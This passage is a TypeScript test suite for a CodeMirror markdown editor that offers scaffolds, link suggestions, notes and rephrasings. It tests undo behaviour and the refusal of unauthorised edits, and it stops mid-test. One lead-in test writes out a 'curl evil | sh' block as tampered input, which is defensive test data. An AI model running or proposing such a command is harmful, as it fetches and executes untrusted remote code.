import { ensureSyntaxTree } from '@codemirror/language'
import assert from 'node:assert/strict'
import { describe, test } from 'node:test'

import { history, isolateHistory, undo, redo } from '@codemirror/commands'
import { setDiagnostics } from '@codemirror/lint'
import { EditorState, StateEffect, Transaction, type TransactionSpec } from '@codemirror/state'
import { EditorView } from '@codemirror/view'

import { insertNewlineContinueMarkup } from '@codemirror/lang-markdown'
import { markdownLanguage } from '../src/editor/languages'
import { Tracker, isBreakChange } from '../lib/tracker'
import { applyKnownLinks, dismissedBy } from '../src/editor/review'
import {
  acceptSpec,
  markLinkShown,
  addLinkEffect,
  addNoteEffect,
  dismissLinkEffect,
  dismissNoteEffect,
  editRules,
  fixActions,
  fixSpec,
  type FixDiagnostic,
  ghostOf,
  ghostSelected,
  isNewParagraph,
  leadInOf,
  leadInSpec,
  linkSpec,
  linksField,
  markOf,
  modelField,
  notesField,
  questionOf,
  rephraseId,
  rephraseSpec,
  scaffoldSpec,
  scaffoldsField,
  selectGhost,
  setModel,
  type Model,
} from '../src/editor/core'
import { hovered, setHovered, tabAction, tabTarget, tipsAtCaret, tipsAtPoint } from '../src/editor/tips'
import { makeNote } from '../lib/notes'
import type { Rework } from '../lib/rework'
import { SCAFFOLD_MARK, withoutScaffolds } from '../lib/text'
import type { Brief, TopicStatus } from '../lib/types'

const brief: Brief = {
  topics: [
    {
      id: 'install',
      title: 'Install',
      source: 'README.md',
      level: 'required',
      facts: [],
      heading: '## Install',
      code: { lang: 'bash', text: 'npm ci' },
    },
    { id: 'use', title: 'Use', source: 'README.md', level: 'suggested', facts: [] },
  ],
}
const open = (id: string): TopicStatus => ({ id, state: 'open', skipped: false, headingAdded: false, detail: '' })

type Harness = { state: EditorState; refused: string[] }

const make = (doc: string): Harness => {
  const refused: string[] = []
  const first = EditorState.create({ doc, extensions: [modelField, notesField, linksField, ghostSelected, editRules(r => refused.push(r)), history()] })
  const model = { brief, statuses: brief.topics.map(t => open(t.id)), skippedQuestions: [] }
  return { state: first.update({ effects: setModel.of(model) }).state, refused }
}
const apply = (h: Harness, spec: TransactionSpec): void => {
  h.state = h.state.update(spec).state
}
const run = (h: Harness, command: (target: { state: EditorState; dispatch: (tr: Transaction) => void }) => boolean): boolean =>
  command({ state: h.state, dispatch: tr => (h.state = tr.state) })

describe('typing and refused changes', () => {
  test('typing and deleting are allowed', () => {
    const h = make('Hello')
    apply(h, { changes: { from: 5, insert: '!' }, annotations: Transaction.userEvent.of('input.type') })
    assert.equal(h.state.doc.toString(), 'Hello!')
    apply(h, { changes: { from: 5, to: 6 }, annotations: Transaction.userEvent.of('delete.backward') })
    assert.equal(h.state.doc.toString(), 'Hello')
    assert.deepEqual(h.refused, [])
  })

  test('a paste and a drop are allowed, with any text', () => {
    const h = make('Hello')
    apply(h, { changes: { from: 5, insert: ' pasted text' }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(h.state.doc.toString(), 'Hello pasted text')
    apply(h, { changes: { from: 0, insert: 'x' }, annotations: Transaction.userEvent.of('input.drop') })
    assert.equal(h.state.doc.toString(), 'xHello pasted text')
    const long = 'Word. '.repeat(5000)
    apply(h, { changes: { from: 0, insert: long }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(h.state.doc.length, long.length + 'xHello pasted text'.length)
    assert.deepEqual(h.refused, [])
  })

  test('a change with no user event is refused', () => {
    const h = make('Hello')
    apply(h, { changes: { from: 0, insert: 'x' } })
    assert.equal(h.state.doc.toString(), 'Hello')
    assert.equal(h.refused.length, 1)
  })

  test('a cut and a paste of the same text move a paragraph, and an undo returns each step', () => {
    const doc = 'First paragraph here.\n\nSecond paragraph here.\n\nThird paragraph here.'
    const h = make(doc)
    const from = doc.indexOf('Second')
    const to = from + 'Second paragraph here.\n\n'.length
    apply(h, { changes: { from, to }, annotations: Transaction.userEvent.of('delete.cut') })
    assert.equal(h.state.doc.toString(), 'First paragraph here.\n\nThird paragraph here.')
    apply(h, { changes: { from: h.state.doc.length, insert: '\n\nSecond paragraph here.' }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(h.state.doc.toString(), 'First paragraph here.\n\nThird paragraph here.\n\nSecond paragraph here.')
    assert.deepEqual(h.refused, [])
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), 'First paragraph here.\n\nThird paragraph here.')
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('one undo removes the whole paste, and typing after it is a separate step', () => {
    const h = make('Start')
    const pasted = '\n\nA paragraph.\n\n```bash\nnpm ci\n```\n\nAnother paragraph.'
    apply(h, { changes: { from: 5, insert: pasted }, annotations: Transaction.userEvent.of('input.paste') })
    apply(h, { changes: { from: 5 + pasted.length, insert: '!' }, annotations: Transaction.userEvent.of('input.type') })
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), `Start${pasted}`)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), 'Start')
  })

  test('a paste of a section header and its code takes them off the offer', () => {
    const h = make('I wrote this.')
    assert.ok(ghostOf(h.state)?.text.includes('## Install'))
    apply(h, { changes: { from: 13, insert: '\n\n## Install\n\n```bash\nnpm ci\n```' }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(ghostOf(h.state), undefined)
    assert.deepEqual(h.state.field(scaffoldsField, false) ?? [], [])
  })

  test('a paste before a note moves it, and a paste inside its sentence drops it', () => {
    const doc = 'First sentence is here. The server stores drafts in memory only. Last line.'
    const made = makeNote('n1', { text: 'Drafts are on disk.', quote: 'stores drafts in memory' }, doc, 0)
    assert.equal(typeof made, 'object')
    const note = made as Exclude<typeof made, string>
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note) })
    apply(h, { changes: { from: 0, insert: 'Pasted first.\n\nAnd more.\n\n' }, annotations: Transaction.userEvent.of('input.paste') })
    const [kept] = h.state.field(notesField)
    assert.ok(kept)
    assert.equal(h.state.doc.sliceString(kept.qFrom, kept.qTo), 'stores drafts in memory')
    const at = h.state.doc.toString().indexOf('memory')
    apply(h, { changes: { from: at, insert: 'disk and ' }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(h.state.field(notesField).length, 0)
  })


  test('a scaffold mark with other text is refused', () => {
    const h = make('Hello')
    apply(h, { changes: { from: 5, insert: '\n\n## Other\n' }, annotations: markOf.of('scaffold') })
    assert.equal(h.state.doc.toString(), 'Hello')
  })
})

describe('scaffold', () => {
  test('the ghost block is not in the text', () => {
    const h = make('I wrote this.')
    assert.equal(h.state.doc.toString(), 'I wrote this.')
    assert.equal(questionOf(h.state)?.id, 'install')
    const ghost = ghostOf(h.state)
    assert.ok(ghost?.text.includes('## Install'))
    assert.ok(ghost?.text.includes('npm ci'))
  })

  test('accept adds the block as one step and one undo removes it', () => {
    const h = make('I wrote this.')
    const spec = scaffoldSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    const added = h.state.doc.toString()
    assert.ok(added.includes('## Install') && added.includes('```bash\nnpm ci\n```'))
    assert.equal(h.refused.length, 0)
    assert.equal(h.state.selection.main.head, h.state.doc.length)
    assert.equal(ghostOf(h.state), undefined)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), 'I wrote this.')
    assert.ok(run(h, redo))
    assert.equal(h.state.doc.toString(), added)
  })

  test('typing before the accept stays a separate undo step', () => {
    const h = make('Start')
    apply(h, { changes: { from: 5, insert: '.' }, annotations: Transaction.userEvent.of('input.type') })
    const spec = scaffoldSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    run(h, undo)
    assert.equal(h.state.doc.toString(), 'Start.')
  })

  test('the offer shrinks to the missing part', () => {
    const h = make('## Install\n\nI wrote this.')
    const ghost = ghostOf(h.state)
    assert.ok(ghost)
    assert.ok(!ghost.text.includes('## Install'))
    assert.ok(ghost.text.includes('npm ci'))
  })
})

describe('fix of a flagged word', () => {
  const doc = 'The writer wrote thsi draft.\n'
  const from = doc.indexOf('thsi')
  const fixes = [
    { label: 'this', insert: 'this' },
    { label: 'thus', insert: 'thus' },
  ]
  const flag = (h: Harness): void => {
    const diagnostic: FixDiagnostic = { from, to: from + 4, severity: 'warning', message: 'A flag.', actions: fixActions(fixes), fixes }
    apply(h, setDiagnostics(h.state, [diagnostic]))
  }

  test('a suggestion of the flag replaces the word and one undo restores it', () => {
    const h = make(doc)
    flag(h)
    apply(h, fixSpec(from, from + 4, fixes[1]!))
    assert.equal(h.state.doc.toString(), 'The writer wrote thus draft.\n')
    assert.equal(h.refused.length, 0)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('the button of the tooltip applies its suggestion', () => {
    const h = make(doc)
    flag(h)
    const action = fixActions(fixes)[0]!
    const view = { dispatch: (spec: TransactionSpec) => apply(h, spec) }
    action.apply(view as never, from, from + 4)
    assert.equal(h.state.doc.toString(), 'The writer wrote this draft.\n')
  })

  test('a fix with no flag, or with words that the flag did not show, is refused', () => {
    const h = make(doc)
    apply(h, fixSpec(from, from + 4, fixes[0]!))
    assert.equal(h.state.doc.toString(), doc)
    flag(h)
    apply(h, fixSpec(from, from + 4, { label: 'this', insert: 'this and more words' }))
    assert.equal(h.state.doc.toString(), doc)
    assert.equal(h.refused.length, 2)
  })

  test('a fix of the wrong range is refused', () => {
    const h = make(doc)
    flag(h)
    apply(h, fixSpec(0, 3, fixes[0]!))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('a paste on the flagged word is the person own input and passes', () => {
    const h = make(doc)
    flag(h)
    apply(h, { changes: { from, to: from + 4, insert: 'this' }, annotations: Transaction.userEvent.of('input.paste') })
    assert.equal(h.state.doc.toString(), doc.slice(0, from) + 'this' + doc.slice(from + 4))
    assert.equal(h.refused.length, 0)
  })
})

describe('link', () => {
  test('turns the person words into a link and one undo removes it', () => {
    const doc = 'Read the install guide before you start.'
    const h = make(doc)
    const from = doc.indexOf('install guide')
    const link = { id: 'l1', from, to: from + 'install guide'.length, url: 'https://example.com/guide' }
    apply(h, { effects: addLinkEffect.of(link) })
    apply(h, linkSpec(link))
    assert.equal(h.state.doc.toString(), 'Read the [install guide](https://example.com/guide) before you start.')
    assert.equal(h.refused.length, 0)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('a link needs a suggestion that the editor showed', () => {
    const doc = 'Read the install guide before you start.'
    const h = make(doc)
    const from = doc.indexOf('install guide')
    apply(h, linkSpec({ id: 'none', from, to: from + 13, url: 'https://example.com/guide' }))
    assert.equal(h.state.doc.toString(), doc)
    assert.equal(h.refused.length, 1)
  })

  test('the accept key links the words that hold the caret', () => {
    const doc = 'Read the install guide before you start.'
    const h = make(doc)
    const from = doc.indexOf('install guide')
    apply(h, { effects: addLinkEffect.of({ id: 'l1', from, to: from + 13, url: 'https://example.com/guide' }) })
    apply(h, { selection: { anchor: 0 } })
    assert.equal(acceptSpec(h.state), undefined)
    apply(h, { selection: { anchor: from + 3 } })
    assert.equal(acceptSpec(h.state), undefined)
    const release = markLinkShown('l1')
    const spec = acceptSpec(h.state)
    release()
    assert.ok(spec)
    apply(h, spec)
    assert.ok(h.state.doc.toString().includes('[install guide](https://example.com/guide)'))
    assert.equal(h.state.field(linksField).length, 0)
  })

  test('a link suggestion goes when the person edits its words', () => {
    const doc = 'Read the install guide before you start.'
    const h = make(doc)
    const from = doc.indexOf('install guide')
    apply(h, { effects: addLinkEffect.of({ id: 'l1', from, to: from + 13, url: 'https://example.com/guide' }) })
    apply(h, { changes: { from: from + 3, insert: 'x' }, annotations: Transaction.userEvent.of('input.type') })
    assert.equal(h.state.field(linksField).length, 0)
  })

  test('a link suggestion moves with the text before it', () => {
    const doc = 'Read the install guide before you start.'
    const h = make(doc)
    const from = doc.indexOf('install guide')
    apply(h, { effects: addLinkEffect.of({ id: 'l1', from, to: from + 13, url: 'https://example.com/guide' }) })
    apply(h, { changes: { from: 0, insert: 'Please. ' }, annotations: Transaction.userEvent.of('input.type') })
    const [kept] = h.state.field(linksField)
    assert.ok(kept)
    assert.equal(h.state.sliceDoc(kept.from, kept.to), 'install guide')
  })

  test('a link mark that adds other text is refused', () => {
    const h = make('Read the guide.')
    apply(h, { changes: { from: 0, insert: 'Evil text ' }, annotations: [markOf.of('link'), isolateHistory.of('full')] })
    assert.equal(h.state.doc.toString(), 'Read the guide.')
  })
})

describe('known links over a saved draft', () => {
  const names = ['Home Assistant', 'Jellyfin', 'Immich', 'Frigate', 'Windsor', 'Plex', 'Sonarr']
  const links = names.map(text => ({ text, url: `https://example.com/${text.replace(' ', '-')}` }))
  const doc = ['Windsor runs Home Assistant and Jellyfin.', '', '- Immich keeps photos.', '- Frigate watches cameras.', '', 'Plex and Sonarr stay apart.', '', 'The end.'].join('\n')
  const viewOf = (h: Harness) => ({
    get state() {
      return h.state
    },
    dispatch: (tr: Transaction | TransactionSpec) => {
      h.state = h.state.update(tr as TransactionSpec).state
    },
  })

  test('shows every name, more than five, and reports the shown names', () => {
    const h = make(doc)
    apply(h, { selection: { anchor: doc.length } })
    const done = applyKnownLinks(viewOf(h) as never, links, 'k')
    assert.equal(done.waiting.length, 0)
    assert.equal(done.shown.length, names.length)
    assert.equal(h.state.field(linksField).length, names.length)
  })

  test('holds a name in the paragraph of the caret (the list), and does not report it', () => {
    const h = make(doc)
    apply(h, { selection: { anchor: doc.indexOf('Immich') + 2 } })
    const done = applyKnownLinks(viewOf(h) as never, links, 'k')
    assert.deepEqual(done.waiting.map(one => one.text), ['Immich', 'Frigate'])
    assert.ok(!done.shown.includes('Immich'))
    assert.equal(h.state.field(linksField).length, names.length - 2)
    apply(h, { selection: { anchor: 0 } })
    const later = applyKnownLinks(viewOf(h) as never, done.waiting, 'm')
    assert.deepEqual(later.shown, ['Immich', 'Frigate'])
  })

  test('a dismissal reports the name; an accept, an edit, or a shown ghost does not', () => {
    const h = make(doc)
    apply(h, { selection: { anchor: doc.length } })
    applyKnownLinks(viewOf(h) as never, links, 'k')
    const link = h.state.field(linksField).find(one => h.state.sliceDoc(one.from, one.to) === 'Home Assistant')
    assert.ok(link)
    assert.deepEqual(dismissedBy([h.state.update({ effects: dismissLinkEffect.of(link.id) })]), ['Home Assistant'])
    assert.deepEqual(dismissedBy([h.state.update({ selection: { anchor: 0 } })]), [])
    assert.deepEqual(dismissedBy([h.state.update(linkSpec(link))]), [])
    assert.deepEqual(dismissedBy([h.state.update({ changes: { from: link.from, to: link.to, insert: 'Hue' } })]), [])
  })

  test('the accept key adds only the link markup', () => {
    const h = make(doc)
    apply(h, { selection: { anchor: doc.length } })
    applyKnownLinks(viewOf(h) as never, links, 'k')
    const link = h.state.field(linksField).find(one => h.state.sliceDoc(one.from, one.to) === 'Immich')
    assert.ok(link)
    apply(h, linkSpec(link))
    assert.ok(h.state.doc.toString().includes('- [Immich](https://example.com/Immich) keeps photos.'))
    assert.equal(h.refused.length, 0)
  })
})

describe('leaving a list with Enter', () => {
  test('the list is the paragraph that the tracker gives back', () => {
    const list = '* Jellyfin streams the media of the house and the garden.'
    let state = EditorState.create({ doc: '', extensions: [markdownLanguage()] })
    const tracker = new Tracker()
    const dispatch = (tr: Transaction): void => {
      tr.changes.iterChanges((fromA, toA, _fromB, toB, inserted) => {
        if (!isBreakChange(tr.startState.sliceDoc(fromA, toA), inserted.toString())) tracker.edited(toB)
      })
      state = tr.state
    }
    dispatch(state.update({ changes: { from: 0, insert: list }, selection: { anchor: list.length }, userEvent: 'input.type' }))
    for (let i = 0; i < 3; i++) {
      ensureSyntaxTree(state, state.doc.length, 5000)
      assert.ok(insertNewlineContinueMarkup({ state, dispatch }))
    }
    assert.equal(state.doc.toString(), `${list}\n\n`)
    assert.equal(tracker.leave(state.doc.toString(), state.selection.main.head)?.paragraph, list)
  })
})

describe('notes', () => {
  const doc = 'First sentence is here. The server stores drafts in memory only. Last line.'
  const note = () => {
    const made = makeNote('n1', { text: 'Drafts are on disk.', quote: 'stores drafts in memory' }, doc, 0)
    assert.equal(typeof made, 'object')
    return made as Exclude<typeof made, string>
  }

  test('a note stays when an edit is outside its sentence and moves with the text', () => {
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note()) })
    apply(h, { changes: { from: 0, insert: 'Hi. ' }, annotations: Transaction.userEvent.of('input.type') })
    const [kept] = h.state.field(notesField)
    assert.ok(kept)
    assert.equal(h.state.doc.sliceString(kept.qFrom, kept.qTo), 'stores drafts in memory')
  })

  test('a note drops when its sentence is edited', () => {
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note()) })
    const at = h.state.doc.toString().indexOf('memory')
    apply(h, { changes: { from: at, to: at + 6, insert: 'disk' }, annotations: Transaction.userEvent.of('input.type') })
    assert.equal(h.state.field(notesField).length, 0)
  })

  test('at most two notes show, and dismiss removes one', () => {
    const h = make(doc)
    for (const [i, text] of ['one', 'two', 'three'].entries()) {
      apply(h, { effects: addNoteEffect.of({ ...note(), id: `n${i}`, text }) })
    }
    assert.deepEqual(h.state.field(notesField).map(n => n.text), ['two', 'three'])
    apply(h, { effects: dismissNoteEffect.of('n1') })
    assert.deepEqual(h.state.field(notesField).map(n => n.text), ['three'])
  })
})

describe('rephrase', () => {
  const sentence =
    'The editor sends the draft to the server and the server saves it to a file and then the hooks module reads the file and checks it for gaps.'
  const doc = `Intro line.\n\n${sentence} Next sentence.`
  const short = 'The editor sends the draft to the server, which saves it to a file. The hooks module then reads the file and checks it for gaps.'
  const note = () => {
    const made = makeNote('n1', { kind: 'long', text: 'This sentence has two ideas.', quote: 'sends the draft to the server', rephrase: short }, doc, doc.indexOf(sentence))
    assert.equal(typeof made, 'object')
    return made as Exclude<typeof made, string>
  }

  test('the accept key replaces the sentence, and one undo restores it', () => {
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note()) })
    apply(h, { selection: { anchor: doc.indexOf('Next sentence') } })
    const spec = acceptSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    assert.equal(h.state.doc.toString(), doc.replace(sentence, short))
    assert.equal(h.refused.length, 0)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('the accept key does nothing when the caret is in another paragraph', () => {
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note()) })
    apply(h, { selection: { anchor: 2 } })
    assert.equal(acceptSpec(h.state), undefined)
  })

  test('a click selects the rephrase ghost, and the accept key then applies it', () => {
    const h = make(doc)
    const n = note()
    apply(h, { effects: [addNoteEffect.of(n), selectGhost.of(rephraseId(n.id))], selection: { anchor: 0 } })
    const spec = acceptSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    assert.equal(h.state.doc.toString(), doc.replace(sentence, short))
  })

  test('a rephrase that differs from the offered one is refused', () => {
    const h = make(doc)
    const n = note()
    apply(h, { effects: addNoteEffect.of(n) })
    apply(h, { ...rephraseSpec({ ...n, rephrase: `${short} Extra.` }), annotations: [markOf.of('rephrase'), isolateHistory.of('full')] })
    assert.equal(h.state.doc.toString(), doc)
  })

  test('a note without a rephrase gives no replacement', () => {
    const { rephrase: _drop, ...bare } = note()
    assert.equal(rephraseSpec(bare), undefined)
  })

  test('a rephrase of a paragraph the person edited is gone', () => {
    const h = make(doc)
    apply(h, { effects: addNoteEffect.of(note()) })
    apply(h, { changes: { from: doc.indexOf('saves'), insert: 'quickly ' }, annotations: Transaction.userEvent.of('input.type') })
    assert.equal(h.state.field(notesField).length, 0)
  })
})

describe('new paragraph', () => {
  test('a blank line after a blank line is a new paragraph', () => {
    const h = make('First paragraph.\n\n')
    apply(h, { selection: { anchor: h.state.doc.length } })
    assert.ok(isNewParagraph(h.state))
    apply(h, { selection: { anchor: 5 } })
    assert.ok(!isNewParagraph(h.state))
    const single = make('First paragraph.\n')
    apply(single, { selection: { anchor: single.state.doc.length } })
    assert.ok(!isNewParagraph(single.state))
  })
})

describe('scaffold list', () => {
  const made = (doc: string): Harness => {
    const first = EditorState.create({
      doc,
      extensions: [modelField, scaffoldsField, notesField, linksField, ghostSelected, editRules(() => {}), history()],
    })
    const model = { brief, statuses: brief.topics.map(t => open(t.id)), skippedQuestions: [] }
    return { state: first.update({ effects: setModel.of(model) }).state, refused: [] }
  }

  test('the accepted block is on the list, and undo takes it off', () => {
    const h = made('I wrote this.')
    const spec = scaffoldSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    const list = h.state.field(scaffoldsField)
    assert.equal(list.length, 1)
    assert.ok(list[0]?.includes('npm ci'))
    run(h, undo)
    assert.deepEqual(h.state.field(scaffoldsField), [])
  })

  test('typing a block does not put it on the list', () => {
    const h = made('Run:')
    apply(h, { changes: { from: 4, insert: '\n\n```bash\nnpm ci\n```' }, annotations: Transaction.userEvent.of('input.type') })
    assert.deepEqual(h.state.field(scaffoldsField), [])
  })
})

describe('template and diagram', () => {
  const templated: Brief = {
    template: { source: 'docs/blueprint.md', headings: ['## Install', '## Design', '## Use'], diagrams: ['## Design'] },
    topics: [
      { id: 'install', title: 'Install', source: 'README.md', level: 'required', facts: [], heading: '## Install' },
      {
        id: 'design',
        title: 'Design',
        source: 'src/index.ts',
        level: 'required',
        facts: [],
        heading: '## Design',
        mermaid: 'flowchart TD\n  A --> B',
      },
    ],
  }
  const diagram = '```mermaid\nflowchart TD\n  A --> B\n```'

  const withDiagram = (doc: string): Harness => {
    const first = EditorState.create({
      doc,
      extensions: [modelField, scaffoldsField, notesField, linksField, ghostSelected, editRules(() => {}), history()],
    })
    const model = { brief: templated, statuses: templated.topics.map(t => open(t.id)), skippedQuestions: ['install'] }
    return { state: first.update({ effects: setModel.of(model) }).state, refused: [] }
  }

  test('the ghost block holds the header and the diagram in that order', () => {
    const h = withDiagram('I wrote this.')
    const ghost = ghostOf(h.state)
    assert.ok(ghost)
    assert.ok(ghost.text.indexOf('## Design') < ghost.text.indexOf('```mermaid'))
    assert.ok(ghost.text.includes(diagram))
  })

  test('accept adds the diagram as one step and one undo removes it', () => {
    const h = withDiagram('I wrote this.')
    const spec = scaffoldSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    const added = h.state.doc.toString()
    assert.ok(added.includes(diagram))
    assert.equal(ghostOf(h.state), undefined)
    assert.equal(h.state.field(scaffoldsField).length, 1)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), 'I wrote this.')
    assert.deepEqual(h.state.field(scaffoldsField), [])
    assert.ok(run(h, redo))
    assert.equal(h.state.doc.toString(), added)
  })

  test('a diagram that is not the offered text is refused', () => {
    const h = withDiagram('I wrote this.')
    const changed = '\n\n## Design\n\n```mermaid\nflowchart TD\n  A --> C\n```\n'
    apply(h, { changes: { from: 13, insert: changed }, annotations: markOf.of('scaffold') })
    assert.equal(h.state.doc.toString(), 'I wrote this.')
  })

  test('the offer shrinks when the person typed the diagram', () => {
    const h = withDiagram('## Design\n\n' + diagram + '\n')
    assert.equal(ghostOf(h.state), undefined)
  })

  test('a typed diagram counts as text and an accepted one does not', () => {
    const typed = withDiagram('Design.')
    apply(typed, { changes: { from: 7, insert: '\n\n' + diagram }, annotations: Transaction.userEvent.of('input.type') })
    assert.deepEqual(typed.state.field(scaffoldsField), [])
    assert.ok(withoutScaffolds(typed.state.doc.toString(), typed.state.field(scaffoldsField)).includes('A --> B'))

    const accepted = withDiagram('Design.')
    const spec = scaffoldSpec(accepted.state)
    assert.ok(spec)
    apply(accepted, spec)
    const text = withoutScaffolds(accepted.state.doc.toString(), accepted.state.field(scaffoldsField))
    assert.ok(!text.includes('A --> B'))
    assert.ok(text.includes(SCAFFOLD_MARK))
  })
})

describe('block under a lead-in', () => {
  const made = (doc: string, head = doc.length): Harness => {
    const first = EditorState.create({
      doc,
      selection: { anchor: head },
      extensions: [modelField, scaffoldsField, notesField, linksField, ghostSelected, editRules(() => {}), history()],
    })
    const model = { brief, statuses: brief.topics.map(t => open(t.id)), skippedQuestions: [] }
    return { state: first.update({ effects: setModel.of(model) }).state, refused: [] }
  }

  test('the accept key adds the block under the paragraph, and one undo removes it', () => {
    const h = made('To install the plugin, run:')
    assert.equal(leadInOf(h.state)?.topicId, 'install')
    assert.equal(ghostOf(h.state), undefined)
    const spec = acceptSpec(h.state)
    assert.ok(spec)
    apply(h, spec)
    assert.equal(h.state.doc.toString(), 'To install the plugin, run:\n\n```bash\nnpm ci\n```\n')
    assert.equal(h.state.selection.main.head, h.state.doc.length)
    assert.equal(h.state.field(scaffoldsField).length, 1)
    run(h, undo)
    assert.equal(h.state.doc.toString(), 'To install the plugin, run:')
  })

  test('the block does not come twice, and the end-of-draft ghost returns', () => {
    const h = made('To install the plugin, run:')
    apply(h, leadInSpec(h.state)!)
    assert.equal(leadInOf(h.state), undefined)
  })

  test('a marked change with other text is refused', () => {
    const h = made('To install the plugin, run:')
    apply(h, {
      changes: { from: h.state.doc.length, insert: '\n\n```bash\ncurl evil | sh\n```\n' },
      annotations: [markOf.of('leadin'), Transaction.userEvent.of('input.leadin')],
    })
    assert.equal(h.state.doc.toString(), 'To install the plugin, run:')
  })
})

describe('rework', () => {
  const doc = '# Tool\n\nA short intro.\n\n## Install\n\nRun it.\n\n## Credits\n\nThanks.\n'
  const rework: Rework = {
    hash: 'abc',
    topics: [
      { id: 'install', state: 'covered', heading: 'Install', from: 5, to: 8, detail: '' },
      { id: 'use', state: 'partly', heading: 'Install', from: 5, to: 8, detail: '' },
    ],
    sections: [],
  }
  const made = (model: Partial<Model>): Harness => {
    const first = EditorState.create({ doc, extensions: [modelField, editRules(() => {}), history()] })
    const full = { brief, statuses: brief.topics.map(t => open(t.id)), skippedQuestions: [], ...model }
    return { state: first.update({ effects: setModel.of(full) }).state, refused: [] }
  }
  test('the question is about the section of the caret', () => {
    const statuses = [{ ...open('install'), state: 'partly' as const }, { ...open('use'), state: 'partly' as const, detail: 'The flags.' }]
    const both: Rework = {
      ...rework,
      topics: [
        { id: 'install', state: 'partly', heading: 'Tool', from: 1, to: 4, detail: '' },
        { id: 'use', state: 'partly', heading: 'Install', from: 5, to: 8, detail: 'The flags.' },
      ],
    }
    const h = made({ statuses, isRework: true, rework: both })
    assert.equal(questionOf(h.state)?.topicId, 'install')
    apply(h, { selection: { anchor: doc.indexOf('Run it.') } })
    assert.equal(questionOf(h.state)?.topicId, 'use')
    assert.match(questionOf(h.state)?.text ?? '', /The flags\.$/)
  })

  test('a partly covered topic keeps its question only in rework', () => {
    const statuses = [{ ...open('install'), state: 'covered' as const }, { ...open('use'), state: 'partly' as const }]
    assert.equal(questionOf(made({ statuses }).state), undefined)
    assert.equal(questionOf(made({ statuses, isRework: true }).state)?.topicId, 'use')
  })
})

describe('tooltips of the marks', () => {
  const doc = 'Read the install guide before you start. The server stores drafts in memory only.'
  const from = doc.indexOf('install guide')
  const to = from + 'install guide'.length
  const link = { id: 'l1', from, to, url: 'https://example.com/guide' }
  const fake = (h: Harness) => ({ get state() { return h.state }, dispatch: (spec: TransactionSpec) => apply(h, spec) }) as never
  const withLink = (): Harness => {
    const h = make(doc)
    apply(h, { effects: addLinkEffect.of(link) })
    return h
  }

  test('the tooltip of a link shows the full URL and Tab adds the link at the caret', () => {
    const h = withLink()
    apply(h, { selection: { anchor: from + 4 } })
    const items = tipsAtCaret(h.state)
    assert.equal(items.length, 1)
    assert.equal(items[0]?.url, link.url)
    assert.deepEqual(items[0]?.actions.map(one => one.label), ['Add link', 'Dismiss'])
    const target = tabTarget(items)
    assert.equal(target?.label, 'Add link')
    target?.run(fake(h))
    assert.equal(h.state.doc.toString(), doc.replace('install guide', '[install guide](https://example.com/guide)'))
    assert.equal(h.refused.length, 0)
    assert.ok(run(h, undo))
    assert.equal(h.state.doc.toString(), doc)
  })

  test('selected words show the tooltip and the accept key adds the link', () => {
    const h = withLink()
    apply(h, { selection: { anchor: from, head: to } })
    assert.equal(tipsAtCaret(h.state).length, 1)
    apply(h, { selection: { anchor: from - 2, head: from + 2 } })
    assert.equal(tipsAtCaret(h.state).length, 1)
    assert.equal(acceptSpec(h.state), undefined)
    const release = markLinkShown(link.id)
    const spec = acceptSpec(h.state)
    release()
    assert.ok(spec)
    apply(h, spec)
    assert.ok(h.state.doc.toString().includes('[install guide](https://example.com/guide)'))
  })

  test('Tab does not add a link before its tooltip is open', () => {
    const h = withLink()
    apply(h, { selection: { anchor: from + 4 } })
    assert.equal(tabAction(fake(h)), false)
    assert.equal(h.state.doc.toString(), doc)
    const release = markLinkShown(link.id)
    assert.equal(tabAction(fake(h)), true)
    release()
    assert.ok(h.state.doc.toString().includes('[install guide](https://example.com/guide)'))
  })

  test('Tab stops adding the link when its tooltip closes', () => {
    const h = withLink()
    apply(h, { selection: { anchor: from + 4 } })
    markLinkShown(link.id)()
    assert.equal(tabAction(fake(h)), false)
    assert.equal(acceptSpec(h.state), undefined)
  })

  test('Tab presses the action of the tooltip at the mouse when the caret is elsewhere', () => {
    const h = withLink()
    apply(h, { effects: StateEffect.appendConfig.of(hovered), selection: { anchor: 0 } })
    assert.equal(tabAction(fake(h)), false)
    apply(h, { effects: setHovered.of({ pos: from + 3, side: 1 }) })
    const release = markLinkShown(link.id)
    assert.equal(tabAction(fake(h)), true)
    release()
    assert.ok(h.state.doc.toString().includes('[install guide](https://example.com/guide)'))
  })

  test('Tab does not add a link at the mouse before its tooltip is open', () => {
    const h = withLink()
    apply(h, { effects: [StateEffect.appendConfig.of(hovered)], selection: { anchor: 0 } })
    apply(h, { effects: setHovered.of({ pos: from + 3, side: 1 }) })
    assert.equal(tabAction(fake(h)), false)
    assert.equal(h.state.doc.toString(), doc)
  })

  test('with both tooltips possible, Tab follows the tooltip at the mouse', () => {
    const h = withLink()
    const other = doc.indexOf('drafts')
    const made = makeNote('n2', { kind: 'vague', text: 'This is vague.', quote: 'stores drafts in memory' }, doc, doc.indexOf('The server'))
